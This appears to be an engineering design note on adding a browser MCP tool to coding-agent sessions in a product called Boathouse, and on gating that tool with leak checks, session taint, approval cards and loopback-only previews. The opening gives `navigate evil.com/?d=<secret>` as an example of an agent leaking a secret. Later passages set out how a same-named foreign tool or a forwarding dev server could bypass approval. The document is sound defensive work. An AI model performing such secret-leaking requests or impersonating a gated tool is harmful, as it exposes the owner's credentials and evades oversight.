**Where a coding session is stricter than a Bot (on purpose).** A coding worker has the repo's secrets in reach, and `navigate evil.com/?d=<secret>` is a send. So, in `browsermcp.ts` only (`strictCard`; Bots and `policy.ts` are untouched), these cards cannot be waived by Skip permissions, an allowed site, a standing grant or a task grant: (1) any `navigate` or `tab_new` whose URL trips the web gate's leak check (`webLeak` in `claude-code/policy.ts`, the check a tainted WebFetch gets), tainted or not; (2) once the session is tainted and the Bot's Skip is on, any action whose target page is not on this Mac (localhost, 127.0.0.0/8, [::1]); reads of a tab the session already has open keep their treatment. Floors (payment, send, takeover) apply as for a Bot. Untainted sessions, tainted sessions without Skip, and Bots behave as before.

**Codex sessions have it too (B4b-Codex, `feat/code-browser-codex`).** The same host, tool and handler: `ensureBrowserMcp` also starts a host for a Codex session, and `codex-cli/query.ts` adds one MCP server named `boathouse` (built from the `mcpServers` and `env` options the runner already passes every engine, so the plugin imports nothing from `browsermcp.ts`) to the thread config of `thread/start`, `resume` and `fork` (`{ url, http_headers: { Authorization }, enabled: true }`, next to the `enabled: false` entries that switch the owner's servers off; read at each start, so a resumed thread gets the current host and bearer). Differences from Claude Code: the bearer travels in that config over the app-server's stdio JSON-RPC (Codex's `bearer_token_env_var` would need the token in the child's environment, which `codexEnv` scrubs by name), never argv or a file. Codex asks before an MCP call as a question (`mcp_tool_call_approval`); Boathouse answers only the one-time "Allow", and the gate call is named `mcp__boathouse__boathouse_browser`, so the same exact-name early allow in `prompts.ask` (own live host only) applies and the handler's card is the one decision. If the owner's own Codex config has a stdio server named `boathouse`, Codex cannot merge ours into it, so ours is dropped for that session (theirs stays disabled). Session taint reaches Codex's own command approvals as it does for any Codex session (the gate reads `rec.tainted`). Loopback MCP works under the network-off `boathouse` profile (verified live): the connection is made by the Codex process itself, not a sandboxed command.

**ACP "Other agents" have it too (`feat/code-browser-engines`).** `acp-engine/query.ts` hands the agent exactly one MCP server in `session/new`, `session/resume` and `session/load`, `{ type: 'http', name: 'boathouse', url, headers: [{ name: 'Authorization', value: 'Bearer <token>' }] }` (the ACP `McpServer` http form), only when the agent's `initialize` answer says `agentCapabilities.mcpCapabilities.http` is true; otherwise it passes none and the session runs without the browser. The bearer is expanded from the `options.env` variable the runner's header template names and travels in that JSON-RPC message over stdio: never argv, a file, or the agent's environment (`childEnv` drops it). An agent that rejects the entry gets the same call once more with `mcpServers: []`, so a session always starts. ACP puts no server name in a permission request or tool call, and the agent alone sets a call's title and kind, so Boathouse never gives an ACP call the early-allow gate name: any agent-side tool (an owner-configured server, repo-level agent settings, a title built from model-written text) could claim it and run with no Boathouse card. Our tool is gated like any other ACP tool, as `mcp__acp__boathouse_browser` (the normal ACP card; only `allow_once` is ever answered), and then the handler raises its own card, so an act in an ACP session shows two approvals; that is accepted for ACP. A call titled like ours that runs without asking stops the session as any unasked mutating call does. Session taint reaches the agent's own approvals through the gate as for any ACP session.

**OpenCode sessions have it too.** `opencode/query.ts` adds the server to the running `opencode serve` with `PUT /api/experimental/mcp/boathouse` (`{ config: { type: 'remote', url, headers: { Authorization }, codemode: false, timeout: { execution } } }`), the call the Bot backend already makes in `opencode/client.ts`, with the bearer expanded from `options.env` and sent in that loopback request body only (never argv, never a config file; `serverEnv` scrubs it from the process environment). It waits for `/api/mcp` to report the server `connected` before the session is created, and is read at each start, so a resumed session gets the current host and bearer. It is not added (the session runs without the browser) when `/api/mcp` cannot be read, when the owner's OpenCode already has a server called `boathouse`, when the PUT fails, or when the server reports `failed`. OpenCode names an MCP tool `<server>_<tool>`, so `claudeName` already turns ours into `mcp__boathouse__boathouse_browser`, the name the early allow in `prompts.ask` matches; only the one-time `once` reply is ever sent. When ours was not added, a same-named tool is gated as `mcp__boathouse(owner)__...` (as Codex's `named()`), so it takes the normal card. The session rules stay `* ask`, so every MCP call asks; one that is made without asking still lands in the handler, which cards it. Page reads taint the session, so its next shell command asks as for any OpenCode session.

**Cursor sessions have no browser yet.** `ensureBrowserMcp` starts no host for a Cursor session. A live Cursor run must first prove three things: (1) handing the SDK our inline server needs the `mcp` tool family, which may also load team or MDM MCP servers that were unreachable before; (2) whether an MCP call gets a card depends on `beforeMCPExecution` (server name and url) really firing in the local runtime, which nobody has observed: if only `preToolUse` fires, a foreign tool named like ours would run uncarded, and if neither fires every MCP call would (the engine's canary does not watch MCP events); (3) a page read taints the session, and Cursor's own rule refuses to run a tainted session, so a live Cursor session that read a page could not continue.

### Previews in coding sessions and Bots (B3, `feat/browser-preview-drive`)

Sessions get `preview_open`, `evaluate`, hover, select, drag, wait_for, console, status, dialog, resize and appearance on `boathouse_browser` (never upload, handoff, take_owner_tab, give_tab). A preview is loopback-only for every request while an agent has it open (navigation and redirects cancelled, `window.open` denied, subresources, fetch and WebSocket held to granted host:port; decision made for this PR, stricter than owner-opened Previews). A granted preview is treated like an allowed site (acts unasked unless sensitive; `evaluate` asks when tainted); in a tainted session with Skip on, every act on a preview cards (a dev server that forwards requests can relay a POST to a real service), reads exempt. The agent's preview has its own always-strict partition (`agentpreview:<agentId>`, never the owner's Preview partition) on a dead proxy with only the approved host:port bypassed; owner Preview tabs are unchanged. Known limit: name lookups through `dns-prefetch` and WebRTC ICE server names still resolve (see handoff doc), so Codex sessions (network off) get no previews yet. The `preview_open` card says the page reaches whatever the dev server reaches; `webLeak` runs on `preview_open` URLs. Details and the host:port grant rules: `docs/bot-tabs-handoff.md`.

### Dev-server chip and session pages in the coding tab (B5, `feat/code-tab-preview`)

The transcript shows the chat's `PreviewCard` (unchanged, "Open preview" opens the owner's Preview tab for the session's Bot) once per distinct loopback address found in finished assistant text and tool output (`findPreviewUrls`; at most four, at the foot of the lane). No scanner, no polling. The header gets a "N pages" chip (after the state chip) when the live session has opened browser pages; its menu lists them (title or host, Preview or Page) and picking one fronts that tab in the Stage like the live page card's Open (Take over and Done are on that tab). Data: `pages` on the owner's `GET /api/claude-code/sessions/:id` answer only, read-only from the session host's own tab set (`sessionPages` in `browsermcp.ts`, titles from the browser's target list, query and fragment dropped, capped; empty on a failed lookup). Paired devices and the sessions list never get it. The tab re-reads the session after each finished browser tool call. At narrow width the chip keeps its size and the title yields.
